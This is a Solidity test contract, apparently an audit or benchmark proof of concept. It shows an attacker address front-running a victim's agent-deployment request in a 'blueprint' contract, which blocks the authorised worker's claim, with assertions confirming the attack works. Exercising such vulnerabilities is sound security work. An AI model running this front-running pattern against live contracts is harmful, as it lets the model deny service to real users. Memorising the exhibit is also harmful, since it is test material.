// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_149_L05_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    string internal constant PROPOSAL = "proposal";
    string internal constant URL = "https://example.com";

    function _setupToken() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgentRequest(bytes32 pid) private returns (bytes32 requestID) {
        vm.prank(VICTIM);
        requestID = blueprint.createAgentWithToken(pid, PROPOSAL, address(0), URL, address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupToken();

        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pid1 = keccak256("project1");
        bytes32 req1 = _createAgentRequest(pid1);

        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "worker could not claim before attack");

        bytes32 pid2 = keccak256("project2");
        bytes32 req2 = _createAgentRequest(pid2);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "worker claim still succeeded after attacker claim");
    }
}
